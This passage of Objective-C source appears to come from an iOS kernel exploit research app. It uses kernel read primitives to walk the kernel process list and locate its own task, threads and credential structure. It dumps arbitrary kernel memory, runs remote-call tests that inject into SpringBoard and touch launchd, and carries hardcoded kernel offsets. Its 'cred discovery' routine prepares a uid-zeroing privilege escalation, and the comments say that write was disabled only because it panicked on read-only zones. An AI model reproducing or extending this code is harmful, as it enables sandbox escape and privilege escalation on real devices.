            emit([NSString stringWithFormat:@"  %-13s %#llx-%#llx %s",
                  segs[i].name, rva, rva + segs[i].size - 1, segs[i].prot]);
        }

        // 3) kernproc and the allproc process list
        uint64_t kernSlot = kStaticKernprocSlot + slide;
        uint64_t kernproc = 0;
        uint64_t ownProc = 0;
        uint32_t mypid = (uint32_t)getpid();
        if (KRead64(kernSlot, &kernproc) && IsKernelPointer(kernproc)) {
            uint32_t kpid = 0;
            BOOL haveKpid = KRead32(kernproc + kProcPid, &kpid);
            emit([NSString stringWithFormat:
                @"kernproc slot @%#llx -> %#llx (pid=%u)",
                kernSlot, kernproc, haveKpid ? kpid : 0xffffffffu]);
            int maxProcs = bulk ? 4096 : 6;
            uint64_t cur = kernproc;
            int count = 0;
            BOOL foundSelf = NO;
            int displayed = 0;
            for (int i = 0; i < maxProcs; i++) {
                uint64_t prev = 0;
                if (!KRead64(cur + kProcListPrev, &prev) ||
                    !IsKernelPointer(prev) || prev == cur) break;
                // allproc head lives in the static kernel image
                if (prev >= info.kernelBase &&
                    prev < info.kernelBase + 0x4200000ULL) break;
                uint64_t leNext = 0;
                if (!KRead64(prev, &leNext) || leNext != cur) break;
                uint32_t pid = 0;
                if (!KRead32(prev + kProcPid, &pid)) break;
                if (pid == 0 || pid > 200000) break;
                BOOL isSelf = (pid == mypid);
                if (isSelf) { foundSelf = YES; ownProc = prev; }
                if (displayed < 24 || isSelf) {
                    uint64_t proRo = 0, procTask = 0;
                    if (KRead64(prev + kProcProcRo, &proRo) &&
                        IsKernelPointer(proRo)) {
                        KRead64(proRo + kProcRoTask, &procTask);
                    }
                    emit([NSString stringWithFormat:
                        @"allproc[%d] proc=%#llx pid=%u proc_ro=%#llx task=%#llx%@",
                        count, prev, pid, proRo, procTask,
                        isSelf ? @"  <-- this app" : @""]);
                    displayed++;
                }
                count++;
                cur = prev;
                if (isSelf) break;
            }
            emit([NSString stringWithFormat:
                @"walked %d processes; own pid %u %@", count, mypid,
                foundSelf ? @"found" : @"not in window"]);
        } else {
            emit([NSString stringWithFormat:
                @"kernproc slot read FAILED @%#llx", kernSlot]);
        }

        // 4) tasks / threads: own task, its queues and thread_ro links
        uint64_t ownProcRo = 0, ownTask = 0, ownCred = 0;
        uint32_t myuid = (uint32_t)getuid();
        uint32_t myeuid = (uint32_t)geteuid();
        emit(@"tasks / threads:");
        if (ownProc && KRead64(ownProc + kProcProcRo, &ownProcRo) &&
            IsKernelPointer(ownProcRo)) {
            KRead64(ownProcRo + kProcRoTask, &ownTask);
            uint8_t roData[0x80] = {0};
            if (KReadAt(ownProcRo, roData, sizeof(roData))) {
                for (int off = 0x18; off + 8 <= 0x80; off += 8) {
                    uint64_t v = 0;
                    memcpy(&v, roData + off, 8);
                    uint64_t cand = v & ~7ULL;
                    uint64_t cq = 0;
                    if (IsKernelPointer(cand) &&
                        KRead64(cand + kCredUid, &cq) &&
                        (uint32_t)cq == myeuid &&
                        (uint32_t)(cq >> 32) == myuid) {
                        ownCred = cand;
                        break;
                    }
                }
            }
            emit([NSString stringWithFormat:
                @"own proc=%#llx proc_ro=%#llx task=%#llx cred=%#llx (uid/ruid %u/%u)",
                ownProc, ownProcRo, ownTask, ownCred, myuid, myeuid]);
            if (IsKernelPointer(ownTask)) {
                // iPhone15,2 / 24B119 offsets derived statically from the bundled
                // kernelcache:
                //  task_threads impl 0xfffffff00a240344:
                //    ldr x25,[task,#0x50]!  (task.threads head, singly-linked)
                //    ldr x25,[thread,#0x400] (thread.task_threads.next)
                //  get_thread_ro 0xfffffff00a277104: ldr x1,[thread,#0x410],
                //    validates owner (tro+0x0) == thread;
                //  tro_proc at +0x18 (read in thread_set_exception_ports_internal
                //    0xfffffff00a1fa7bc), tro_task at +0x28.
                const uint32_t kTB_TaskThreads = 0x50;
                const uint32_t kTB_TaskThreadCount = 0x78;
                const uint32_t kTB_ThreadChainNext = 0x400;
                const uint32_t kTB_ThreadTTro = 0x410;
                const uint32_t kTB_TroOwner = 0x0;
                const uint32_t kTB_TroProc = 0x18;
                const uint32_t kTB_TroTask = 0x28;

                uint32_t threadCount = 0;
                KRead32(ownTask + kTB_TaskThreadCount, &threadCount);
                emit([NSString stringWithFormat:
                    @"task.thread_count@task+%#x = %u", kTB_TaskThreadCount, threadCount]);

                uint64_t head = ownTask + kTB_TaskThreads;
                uint64_t node = 0;
                if (!KRead64(head, &node) || !IsKernelPointer(node) ||
                    (gZoneMapMin && !InZoneRange(node)) || node == head) {
                    node = 0;
                }
                if (node == 0) {
                    emit([NSString stringWithFormat:
                        @"thread queue @task+%#x: empty or unreadable", kTB_TaskThreads]);
                } else {
                    emit([NSString stringWithFormat:
                        @"thread queue @task+%#x -> %#llx", kTB_TaskThreads, node]);
                }

                uint64_t startNode = node;
                int ti = 0;
                for (; node != 0 && node != head && ti < 8; ti++) {
                    uint64_t next = 0, tro = 0;
                    BOOL hasNext = KRead64(node + kTB_ThreadChainNext, &next) &&
                                   IsKernelPointer(next);
                    BOOL hasTro = KRead64(node + kTB_ThreadTTro, &tro) &&
                                  IsKernelPointer(tro) &&
                                  (!gZoneMapMin || InZoneRange(tro));
                    NSString *troDesc = @"tro=unreadable/out-of-zone";
                    if (hasTro) {
                        uint64_t owner = 0, troProc = 0, troTask = 0;
                        BOOL ownerOK = KRead64(tro + kTB_TroOwner, &owner) && owner == node;
                        BOOL procOK = KRead64(tro + kTB_TroProc, &troProc) && troProc == ownProc;
                        BOOL taskOK = KRead64(tro + kTB_TroTask, &troTask) && troTask == ownTask;
                        troDesc = [NSString stringWithFormat:
                            @"tro=%#llx owner=%@ proc=%#llx(%@) task=%#llx(%@)",
                            tro, ownerOK ? @"ok" : @"MISMATCH",
                            troProc, procOK ? @"ok" : @"MISMATCH",
                            troTask, taskOK ? @"ok" : @"MISMATCH"];
                    }
                    emit([NSString stringWithFormat:
                        @"  thread[%d] @%#llx chain_next=%#llx %@",
                        ti, node, hasNext ? next : 0, troDesc]);
                    if (!hasNext || next == head || next == startNode) break;
                    if (gZoneMapMin && !InZoneRange(next)) break;
                    node = next;
                }
            } else {
                emit(@"own task pointer invalid");
            }
        } else {
            emit(@"own proc not in allproc window; task/threads skipped");
        }

        // 5) zone map: zone_info.zi_map_range at a static address found in
        // the 24B119 kernelcache (panic's "Zone map:" print reads [x19] and
        // [x19+8] at 0xfffffff007bcb090). One 16-byte read.
        emit(@"zone map:");
        {
            const uint64_t kStaticZoneMapRange = 0xfffffff007bcb090ULL;
            uint64_t zmAddr = kStaticZoneMapRange + slide;
            uint64_t zmin = 0, zmax = 0;
            if (KRead64(zmAddr, &zmin) && KRead64(zmAddr + 8, &zmax) &&
                IsKernelPointer(zmin) && IsKernelPointer(zmax) && zmax > zmin) {
                emit([NSString stringWithFormat:
                    @"range @%#llx: %#llx-%#llx size=%#llx%@",
                    zmAddr, zmin, zmax, zmax - zmin,
                    (zmax - zmin) == 0x600000000ULL ? @" (24 GiB)" : @" (unexpected size)"]);
                emit([NSString stringWithFormat:
                    @"in range: task=%@ cred=%@ proc=%@",
                    (ownTask >= zmin && ownTask < zmax) ? @"IN" : @"out",
                    (ownCred >= zmin && ownCred < zmax) ? @"IN" : @"out",
                    (ownProc >= zmin && ownProc < zmax) ? @"IN" : @"out"]);
            } else {
                emit([NSString stringWithFormat:
                    @"range read failed at %#llx (%#llx / %#llx)",
                    zmAddr, zmin, zmax]);
            }
        }

        // 6) kexts: fileset entries of the bundled kernelcache, verified live
        emit(@"kexts (bundled kernelcache fileset entries; header verified live):");
        NSString *kcpath = BundledKernelcachePath();
        if (!kcpath) {
            emit(@"  bundled kernelcache not found in app resources");
        } else {
            NSMutableArray *rows = [NSMutableArray array];
            uint64_t kentry = 0;
            int kc = kslide_enumerate_kexts(kcpath.UTF8String,
                                             (__bridge void *)rows,
                                             CollectKextEntry, &kentry);
            if (kc <= 0) {
                emit([NSString stringWithFormat:@"  fileset enumeration failed (%d)", kc]);
            } else {
                int live = 0, nkext = 0;
                for (NSArray *r in rows) {
                    if (r.count < 4) continue;
                    NSString *name = r[0];
                    uint64_t vmaddr = [r[1] unsignedLongLongValue];
                    uint64_t fileoff = [r[2] unsignedLongLongValue];
                    NSString *uuid = r[3];
                    BOOL isKernel = [name isEqualToString:@"com.apple.kernel"];
                    uint64_t hdr = (kentry && vmaddr >= kentry)
                        ? info.kernelBase + (vmaddr - kentry) : 0;
                    BOOL mapped = NO;
                    uint32_t ft = 0;
                    if (hdr) {
                        uint8_t m[16];
                        if (KReadAt(hdr, m, sizeof(m))) {
                            uint32_t magic = 0;
                            memcpy(&magic, m, 4);
                            memcpy(&ft, m + 12, 4);
                            mapped = (magic == 0xfeedfacfU);
                        }
                    }
                    if (mapped) live++;
                    if (!isKernel) nkext++;
                    emit([NSString stringWithFormat:
                        @"  %@ %@ hdr=%#llx fileoff=%#llx uuid=%@ live=%@%@",
                        isKernel ? @"kernel" : @"kext  ", name, hdr, fileoff, uuid,
                        mapped ? @"ok" : @"FAIL",
                        (!isKernel && mapped && ft != 0xb)
                            ? [NSString stringWithFormat:@" (filetype=%u)", ft]
                            : @""]);
                }
                emit([NSString stringWithFormat:
                    @"  %d fileset entries (%d kexts); %d headers verified live",
                    (int)rows.count, nkext, live]);
            }
        }

        // 7) live code checks at known entry points
        uint64_t checks[2] = { kStaticGetpidAddr + slide,
                               kStaticGetuidAddr + slide };
        const char *names[2] = { "getpid", "getuid" };
        for (int i = 0; i < 2; i++) {
            uint64_t w0 = 0, w1 = 0;
            if (KRead64(checks[i], &w0) && KRead64(checks[i] + 8, &w1)) {
                emit([NSString stringWithFormat:
                    @"%s @%#llx live=%016llx %016llx", names[i],
                    checks[i], w0, w1]);
            } else {
                emit([NSString stringWithFormat:@"%s @%#llx read FAILED",
                      names[i], checks[i]]);
            }
        }

        // 5) optional arbitrary address dump
        uint64_t ask = 0;
        if (ParseHexAddress(addressText, &ask)) {
            uint8_t bytes[64] = {0};
            if (KReadAt(ask, bytes, sizeof(bytes))) {
                emit([NSString stringWithFormat:@"dump @%#llx:", ask]);
                for (int off = 0; off < 64; off += 16) {
                    NSMutableString *hex = [NSMutableString string];
                    for (int j = 0; j < 16; j++) {
                        [hex appendFormat:@"%02x ", bytes[off + j]];
                    }
                    emit([NSString stringWithFormat:@"%#llx: %@",
                          ask + (uint64_t)off, hex]);
                }
            } else {
                emit([NSString stringWithFormat:@"dump @%#llx read FAILED", ask]);
            }
        } else if (addressText.length) {
            emit([NSString stringWithFormat:@"address field not hex: %@",
                  addressText]);
        }

        if (bulk) {
            int closeStatus = krw_kread_bulk_session_end();
            emit(closeStatus == KRWStatusOK ? @"bulk read session: closed"
                                            : @"bulk read session: close FAILED");
        }
        [self writeReportFile:report name:@"kernel-peek.txt"];
        [self finishExternal:@"KERNEL PEEK" status:KRWStatusOK];
    });
}

- (void)runRemoteCallSelfTest
{
    if (self.running) return;
    self.running = YES;
    [self setAllButtonsEnabled:NO];
    self.output.text = self.headerText;
    [self resetLogFile];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSMutableArray<NSString *> *report = [NSMutableArray array];
        void (^emit)(NSString *) = ^(NSString *line) {
            [report addObject:line];
            [self appendDurable:line];
            [self appendUIOnly:line];
        };
        void (^done)(int) = ^(int status) {
            [self writeReportFile:report name:@"remote-call-selftest.txt"];
            [self finishExternal:@"REMOTE CALL SELF-TEST" status:status];
        };
        krw_log_block_t logger = ^(NSString *line) { [self appendLog:line]; };
        emit(@"== REMOTE CALL SELF-TEST (OWN TASK) ==");
        int status = [self ensureReadyWithLogger:logger];
        if (status != KRWStatusOK) {
            emit([NSString stringWithFormat:@"init failed: %@",
                  krw_last_error() ?: @"unknown"]);
            done(status);
            return;
        }
        KRWInfo info = krw_info();
        rc_compat_init(info.kernelSlide);

        BOOL bulk = (krw_kread_bulk_session_begin() == KRWStatusOK);
        emit(bulk ? @"read mode: acknowledged bulk cache"
                  : @"read mode: sealed single reads (slow)");
        RCResetLog();
        RCLogLine(@"== RC SELF-TEST begin ==");

        RCLogLine(@"[main] calling statetest (no exctest this run)");
        int r2 = frankiesl0p_rc_statetest();
        emit([NSString stringWithFormat:@"statetest: %@ (%d)",
              r2 == 0 ? @"PASS" : @"FAIL", r2]);
        RCLogLine([NSString stringWithFormat:@"[summary] statetest=%d", r2]);

        if (bulk) {
            int closeStatus = krw_kread_bulk_session_end();
            emit(closeStatus == KRWStatusOK ? @"bulk read session: closed"
                                            : @"bulk read session: close FAILED");
        }
        BOOL ok = (r2 == 0);
        RCLogLine([NSString stringWithFormat:@"[summary] overall=%d",
                   ok ? 0 : -1]);
        emit(ok ? @"statetest PASS"
                : @"statetest FAILED");
        done(ok ? KRWStatusOK : KRWStatusPrimitiveFailed);
    });
}

- (void)runRemoteCallInstTest
{
    if (self.running) return;
    self.running = YES;
    [self setAllButtonsEnabled:NO];
    self.output.text = self.headerText;
    [self resetLogFile];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSMutableArray<NSString *> *report = [NSMutableArray array];
        void (^emit)(NSString *) = ^(NSString *line) {
            [report addObject:line];
            [self appendDurable:line];
            [self appendUIOnly:line];
        };
        void (^done)(int) = ^(int status) {
            [self writeReportFile:report name:@"remote-call-insttest.txt"];
            [self finishExternal:@"RC INSTTEST" status:status];
        };
        krw_log_block_t logger = ^(NSString *line) { [self appendLog:line]; };
        emit(@"== RC INSTTEST (OWN TASK) ==");
        int status = [self ensureReadyWithLogger:logger];
        if (status != KRWStatusOK) {
            emit([NSString stringWithFormat:@"init failed: %@",
                  krw_last_error() ?: @"unknown"]);
            done(status);
            return;
        }
        KRWInfo info = krw_info();
        rc_compat_init(info.kernelSlide);

        BOOL bulk = (krw_kread_bulk_session_begin() == KRWStatusOK);
        emit(bulk ? @"read mode: acknowledged bulk cache"
                  : @"read mode: sealed single reads (slow)");
        RCResetLog();
        RCLogLine(@"== RC INSTTEST begin ==");
        RCLogLine(@"[main] calling insttest");
        int r = frankiesl0p_rc_insttest();
        emit([NSString stringWithFormat:@"insttest: %@ (%d)",
              r == 0 ? @"PASS" : @"FAIL", r]);
        RCLogLine([NSString stringWithFormat:@"[summary] insttest=%d", r]);
        if (bulk) {
            int closeStatus = krw_kread_bulk_session_end();
            emit(closeStatus == KRWStatusOK ? @"bulk read session: closed"
                                            : @"bulk read session: close FAILED");
        }
        emit(r == 0 ? @"insttest PASS" : @"insttest FAILED");
        done(r == 0 ? KRWStatusOK : KRWStatusPrimitiveFailed);
    });
}

- (void)runRemoteCallSbTest
{
    if (self.running) return;
    self.running = YES;
    [self setAllButtonsEnabled:NO];
    self.output.text = self.headerText;
    [self resetLogFile];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSMutableArray<NSString *> *report = [NSMutableArray array];
        void (^emit)(NSString *) = ^(NSString *line) {
            [report addObject:line];
            [self appendDurable:line];
            [self appendUIOnly:line];
        };
        void (^done)(int) = ^(int status) {
            [self writeReportFile:report name:@"remote-call-sbtest.txt"];
            [self finishExternal:@"RC SBTEST" status:status];
        };
        krw_log_block_t logger = ^(NSString *line) { [self appendLog:line]; };
        emit(@"== RC SBTEST (SPRINGBOARD) ==");
        int status = [self ensureReadyWithLogger:logger];
        if (status != KRWStatusOK) {
            emit([NSString stringWithFormat:@"init failed: %@",
                  krw_last_error() ?: @"unknown"]);
            done(status);
            return;
        }
        KRWInfo info = krw_info();
        rc_compat_init(info.kernelSlide);

        BOOL bulk = (krw_kread_bulk_session_begin() == KRWStatusOK);
        emit(bulk ? @"read mode: acknowledged bulk cache"
                  : @"read mode: sealed single reads (slow)");
        RCResetLog();
        RCLogLine(@"== RC SBTEST begin ==");
        RCLogLine(@"[main] calling sbtest");
        int r = frankiesl0p_rc_sbtest();
        emit([NSString stringWithFormat:@"sbtest: %@ (%d)",
              r == 0 ? @"PASS" : @"FAIL", r]);
        RCLogLine([NSString stringWithFormat:@"[summary] sbtest=%d", r]);
        if (bulk) {
            int closeStatus = krw_kread_bulk_session_end();
            emit(closeStatus == KRWStatusOK ? @"bulk read session: closed"
                                            : @"bulk read session: close FAILED");
        }
        emit(r == 0 ? @"sbtest PASS" : @"sbtest FAILED");
        done(r == 0 ? KRWStatusOK : KRWStatusPrimitiveFailed);
    });
}

- (void)runRemoteCallRecon
{
    if (self.running) return;
    self.running = YES;
    [self setAllButtonsEnabled:NO];
    self.output.text = self.headerText;
    [self resetLogFile];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSMutableArray<NSString *> *report = [NSMutableArray array];
        void (^emit)(NSString *) = ^(NSString *line) {
            [report addObject:line];
            [self appendDurable:line];
            [self appendUIOnly:line];
        };
        void (^done)(int) = ^(int status) {
            [self writeReportFile:report name:@"remote-call-recon.txt"];
            [self finishExternal:@"RC RECON" status:status];
        };
        krw_log_block_t logger = ^(NSString *line) { [self appendLog:line]; };
        emit(@"== RC RECON (READ ONLY) ==");
        int status = [self ensureReadyWithLogger:logger];
        if (status != KRWStatusOK) {
            emit([NSString stringWithFormat:@"init failed: %@",
                  krw_last_error() ?: @"unknown"]);
            done(status);
            return;
        }
        KRWInfo info = krw_info();
        rc_compat_init(info.kernelSlide);

        BOOL bulk = (krw_kread_bulk_session_begin() == KRWStatusOK);
        emit(bulk ? @"read mode: acknowledged bulk cache"
                  : @"read mode: sealed single reads (slow)");
        RCResetLog();
        RCLogLine(@"== RC RECON begin (read-only) ==");
        RCLogLine(@"[main] calling recon (read-only)");
        int r = frankiesl0p_rc_recon();
        emit([NSString stringWithFormat:@"recon: %@ (%d)",
              r == 0 ? @"DONE" : @"FAIL", r]);
        RCLogLine([NSString stringWithFormat:@"[summary] recon=%d", r]);
        if (bulk) {
            int closeStatus = krw_kread_bulk_session_end();
            emit(closeStatus == KRWStatusOK ? @"bulk read session: closed"
                                            : @"bulk read session: close FAILED");
        }
        emit(r == 0 ? @"recon DONE" : @"recon FAILED");
        done(r == 0 ? KRWStatusOK : KRWStatusPrimitiveFailed);
    });
}

- (void)runRemoteCallDemo
{
    if (self.running) return;
    self.running = YES;
    [self setAllButtonsEnabled:NO];
    self.output.text = self.headerText;
    [self resetLogFile];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSMutableArray<NSString *> *report = [NSMutableArray array];
        void (^emit)(NSString *) = ^(NSString *line) {
            [report addObject:line];
            [self appendDurable:line];
            [self appendUIOnly:line];
        };
        void (^done)(int) = ^(int status) {
            [self writeReportFile:report name:@"remote-call-demo.txt"];
            [self finishExternal:@"RC DEMO" status:status];
        };
        krw_log_block_t logger = ^(NSString *line) { [self appendLog:line]; };
        emit(@"== RC DEMO (SPRINGBOARD OVERLAY) ==");
        int status = [self ensureReadyWithLogger:logger];
        if (status != KRWStatusOK) {
            emit([NSString stringWithFormat:@"init failed: %@",
                  krw_last_error() ?: @"unknown"]);
            done(status);
            return;
        }
        KRWInfo info = krw_info();
        rc_compat_init(info.kernelSlide);

        BOOL bulk = (krw_kread_bulk_session_begin() == KRWStatusOK);
        emit(bulk ? @"read mode: acknowledged bulk cache"
                  : @"read mode: sealed single reads (slow)");
        RCResetLog();
        RCLogLine(@"== RC DEMO begin ==");
        RCLogLine(@"[main] calling rc_run");
        int r = rc_run(^(NSInteger stage) {
            RCLogLine([NSString stringWithFormat:@"[main] demo stage %ld",
                       (long)stage]);
        });
        emit([NSString stringWithFormat:@"demo: %@ (%d)",
              r == 0 ? @"PASS" : @"FAIL", r]);
        RCLogLine([NSString stringWithFormat:@"[summary] demo=%d", r]);
        if (bulk) {
            int closeStatus = krw_kread_bulk_session_end();
            emit(closeStatus == KRWStatusOK ? @"bulk read session: closed"
                                            : @"bulk read session: close FAILED");
        }
        emit(r == 0 ? @"demo PASS" : @"demo FAILED");
        done(r == 0 ? KRWStatusOK : KRWStatusPrimitiveFailed);
    });
}

- (void)runRemoteCallPreflight
{
    if (self.running) return;
    self.running = YES;
    [self setAllButtonsEnabled:NO];
    self.output.text = self.headerText;
    [self resetLogFile];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSMutableArray<NSString *> *report = [NSMutableArray array];
        void (^emit)(NSString *) = ^(NSString *line) {
            [report addObject:line];
            [self appendDurable:line];
            [self appendUIOnly:line];
        };
        void (^done)(int) = ^(int status) {
            [self writeReportFile:report name:@"remote-call-preflight.txt"];
            [self finishExternal:@"REMOTE CALL PREFLIGHT" status:status];
        };
        krw_log_block_t logger = ^(NSString *line) { [self appendLog:line]; };
        emit(@"== REMOTE CALL PREFLIGHT (READ-ONLY) ==");
        int status = [self ensureReadyWithLogger:logger];
        if (status != KRWStatusOK) {
            emit([NSString stringWithFormat:@"init failed: %@",
                  krw_last_error() ?: @"unknown"]);
            done(status);
            return;
        }
        if (!krw_remotecall_preflight_is_supported()) {
            emit([NSString stringWithFormat:
                @"no RemoteCall offsets for %@ / %@",
                SystemValue("hw.machine"), SystemValue("kern.osversion")]);
            done(KRWStatusOutOfRange);
            return;
        }

        BOOL bulk = (krw_kread_bulk_session_begin() == KRWStatusOK);
        emit(bulk ? @"read mode: acknowledged bulk cache"
                  : @"read mode: sealed single reads (slow)");

        krw_log_block_t plog = ^(NSString *line) {
            [report addObject:line];
            [self appendDurable:line];
            [self appendUIOnly:line];
        };
        KRWRemoteCallObjects objects = {0};
        NSError *error = nil;
        BOOL ok = krw_remotecall_preflight(&objects, plog, &error);
        emit([NSString stringWithFormat:
            @"objects self_proc=%#llx self_proc_ro=%#llx self_task=%#llx "
            @"self_map=%#llx self_space=%#llx self_thread=%#llx "
            @"launchd_proc=%#llx launchd_task=%#llx",
            objects.selfProc, objects.selfProcRO, objects.selfTask,
            objects.selfMap, objects.selfSpace, objects.selfThread,
            objects.launchdProc, objects.launchdTask]);
        if (!ok) {
            emit([NSString stringWithFormat:@"preflight FAILED: %@",
                  error.localizedDescription ?: @"unknown error"]);
        } else {
            emit(@"preflight PASS (read-only)");
        }
        if (bulk) {
            int closeStatus = krw_kread_bulk_session_end();
            emit(closeStatus == KRWStatusOK ? @"bulk read session: closed"
                                            : @"bulk read session: close FAILED");
        }
        done(ok ? KRWStatusOK : KRWStatusPrimitiveFailed);
    });
}

- (void)runPoc
{
    if (self.running) return;
    self.running = YES;
    [self setAllButtonsEnabled:NO];
    self.output.text = self.headerText;
    [self resetLogFile];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSMutableArray<NSString *> *report = [NSMutableArray array];
        void (^emit)(NSString *) = ^(NSString *line) {
            [report addObject:line];
            [self appendDurable:line];
            [self appendUIOnly:line];
        };
        void (^done)(int) = ^(int status) {
            [self writeReportFile:report name:@"cred-discovery.txt"];
            [self finishExternal:@"CRED DISCOVERY" status:status];
        };
        krw_log_block_t logger = ^(NSString *line) { [self appendLog:line]; };
        emit(@"== CRED / SANDBOX DISCOVERY (READ-ONLY) ==");
        int status = [self ensureReadyWithLogger:logger];
        if (status != KRWStatusOK) {
            emit([NSString stringWithFormat:@"init failed: %@",
                  krw_last_error() ?: @"unknown"]);
            done(status);
            return;
        }
        KRWInfo info = krw_info();
        uint64_t slide = info.kernelSlide;
        uint32_t mypid = (uint32_t)getpid();
        uid_t myuid = getuid();
        uid_t myeuid = geteuid();
        emit([NSString stringWithFormat:
            @"pid=%u uid=%u euid=%u slide=%#llx base=%#llx",
            mypid, myuid, myeuid, slide, info.kernelBase]);

        emit(@"-- before (sandboxed) --");
        emit(ProbeOpen(@"/private/var/root"));
        emit(ProbeDir(@"/private/var/mobile/Containers/Data/Application"));
        emit(ProbeOpen(@"/private/var/mobile/Library/Preferences/.GlobalPreferences.plist"));

        BOOL bulk = (krw_kread_bulk_session_begin() == KRWStatusOK);
        emit(bulk ? @"read mode: acknowledged bulk cache"
                  : @"read mode: sealed single reads (slow)");

        uint64_t kernSlot = kStaticKernprocSlot + slide;
        uint64_t kernproc = 0;
        if (!KRead64(kernSlot, &kernproc) || !IsKernelPointer(kernproc)) {
            emit(@"FAIL: cannot read kernproc pointer");
            if (bulk) krw_kread_bulk_session_end();
            done(KRWStatusPrimitiveFailed);
            return;
        }
        uint32_t kpid = 0xffffffffu;
        if (!KRead32(kernproc + kProcPid, &kpid) || kpid != 0) {
            emit([NSString stringWithFormat:
                @"FAIL: kernproc pid validation failed (pid=%u)", kpid]);
            if (bulk) krw_kread_bulk_session_end();
            done(KRWStatusVerificationFailed);
            return;
        }
        emit([NSString stringWithFormat:@"kernproc=%#llx (pid=0 verified)",
              kernproc]);

        uint64_t myproc = 0;
        uint64_t cur = kernproc;
        int maxProcs = bulk ? 160 : 12;
        for (int i = 0; i < maxProcs; i++) {
            uint64_t prev = 0;
            if (!KRead64(cur + kProcListPrev, &prev) ||
                !IsKernelPointer(prev) || prev == cur) break;
            if (prev >= info.kernelBase &&
                prev < info.kernelBase + 0x4200000ULL) break;
            uint64_t leNext = 0;
            if (!KRead64(prev, &leNext) || leNext != cur) break;
            uint32_t pid = 0;
            if (!KRead32(prev + kProcPid, &pid) || pid == 0 || pid > 200000) break;
            if (pid == mypid) { myproc = prev; break; }
            cur = prev;
        }
        if (!myproc) {
            emit(@"FAIL: own proc not found in allproc walk");
            if (bulk) krw_kread_bulk_session_end();
            done(KRWStatusVerificationFailed);
            return;
        }
        emit([NSString stringWithFormat:@"own proc=%#llx (pid=%u verified)",
              myproc, mypid]);

        uint64_t procro = 0, backref = 0, task = 0, mycred = 0;
        uint32_t csflags = 0;
        if (!KRead64(myproc + kProcProcRo, &procro) ||
            !IsKernelPointer(procro)) {
            emit(@"FAIL: p_proc_ro pointer invalid");
            if (bulk) krw_kread_bulk_session_end();
            done(KRWStatusVerificationFailed);
            return;
        }
        if (!KRead64(procro + kProcRoProPr, &backref) || backref != myproc) {
            emit([NSString stringWithFormat:
                @"FAIL: proc_ro backref mismatch (got %#llx)", backref]);
            if (bulk) krw_kread_bulk_session_end();
            done(KRWStatusVerificationFailed);
            return;
        }
        KRead64(procro + kProcRoTask, &task);
        KRead32(procro + kProcRoCsFlags, &csflags);
        emit([NSString stringWithFormat:@"proc_ro=%#llx task=%#llx csflags=%#x",
              procro, task, csflags]);

        // Dump proc_ro fields and discover the p_ucred slot by checking
        // which pointer-valued qword resolves to a cred whose cr_uid and
        // cr_ruid match this process's geteuid() and getuid().
        uint8_t roData[0x80] = {0};
        uint64_t credOffset = 0;
        if (KReadAt(procro, roData, sizeof(roData))) {
            NSMutableString *roDump = [NSMutableString string];
            for (int off = 0x10; off < 0x80; off += 8) {
                uint64_t v = 0;
                memcpy(&v, roData + off, 8);
                [roDump appendFormat:@"+%02x=%016llx ", off, v];
                if (credOffset == 0 && off >= 0x18) {
                    uint64_t cand = v & ~7ULL;
                    if (IsKernelPointer(cand)) {
                        uint64_t cq = 0;
                        if (KRead64(cand + kCredUid, &cq) &&
                            (uint32_t)cq == (uint32_t)myeuid &&
                            (uint32_t)(cq >> 32) == (uint32_t)myuid) {
                            credOffset = (uint64_t)off;
                            mycred = cand;
                        }
                    }
                }
            }
            emit([NSString stringWithFormat:@"proc_ro dump: %@", roDump]);
        } else {
            emit(@"FAIL: proc_ro read failed");
        }
        if (!mycred) {
            emit(@"FAIL: could not locate p_ucred in proc_ro (no matching uid/ruid); no writes");
            if (bulk) krw_kread_bulk_session_end();
            done(KRWStatusVerificationFailed);
            return;
        }
        uint64_t uidq = 0;
        if (!KRead64(mycred + kCredUid, &uidq)) {
            emit(@"FAIL: cannot read cred uid fields");
            if (bulk) krw_kread_bulk_session_end();
            done(KRWStatusVerificationFailed);
            return;
        }
        uint32_t credEuid = (uint32_t)(uidq & 0xffffffffULL);
        uint32_t credRuid = (uint32_t)(uidq >> 32);
        uint64_t cref = 0;
        KRead64(mycred + kCredRef, &cref);
        emit([NSString stringWithFormat:
            @"cred=%#llx at proc_ro+%#llx cr_ref=%llu euid=%u uid=%u",
            mycred, credOffset, cref, credEuid, credRuid]);

        uint64_t kproc_ro = 0, kcred = 0, kuidq = 0, kback = 0;
        BOOL kprocOK = KRead64(kernproc + kProcProcRo, &kproc_ro) &&
            IsKernelPointer(kproc_ro) &&
            KRead64(kproc_ro + kProcRoProPr, &kback) && kback == kernproc;
        BOOL kcredOK = kprocOK &&
            KRead64(kproc_ro + credOffset, &kcred) &&
            IsKernelPointer(kcred) &&
            KRead64(kcred + kCredUid, &kuidq) &&
            (uint32_t)kuidq == 0 && (uint32_t)(kuidq >> 32) == 0;
        emit([NSString stringWithFormat:
            @"kernproc proc_ro=%#llx cred=%#llx (uid/ruid 0: %@)",
            kproc_ro, kcred, kcredOK ? @"yes" : @"no"]);

        emit([NSString stringWithFormat:
            @"ordering: mycred=%#llx kerncred=%#llx", mycred, kcred]);

        if (bulk) {
            int closeStatus = krw_kread_bulk_session_end();
            emit(closeStatus == KRWStatusOK ? @"bulk read session: closed"
                                            : @"bulk read session: close FAILED");
        }

        // Write stage intentionally removed. On iOS 27 (A14+ with SPTM) the
        // cred zone, proc_ro zone and mac-label zone are mapped read-only:
        // a previous build's kzero64 write to cred+0x18 took a permission
        // fault in the SPTM RO submap (data abort, FAR = cred+0x18) and
        // panicked. Both candidate targets below live in that RO region, so
        // no kernel store from this app can change them without an SPTM
        // bypass. Everything above is read-only and safe to re-run.
        emit(@"-- write stage: disabled (SPTM read-only zone) --");
        emit([NSString stringWithFormat:
            @"cred=%#llx uid/ruid@%#llx proc_ro->p_ucred@%#llx (both in RO submap; writes would fault)",
            mycred, mycred + kCredUid, procro + credOffset]);
        emit(@"not attempted: kzero64 on cred uid/ruid, kmax64 on p_ucred (previous build panicked on write 1)");
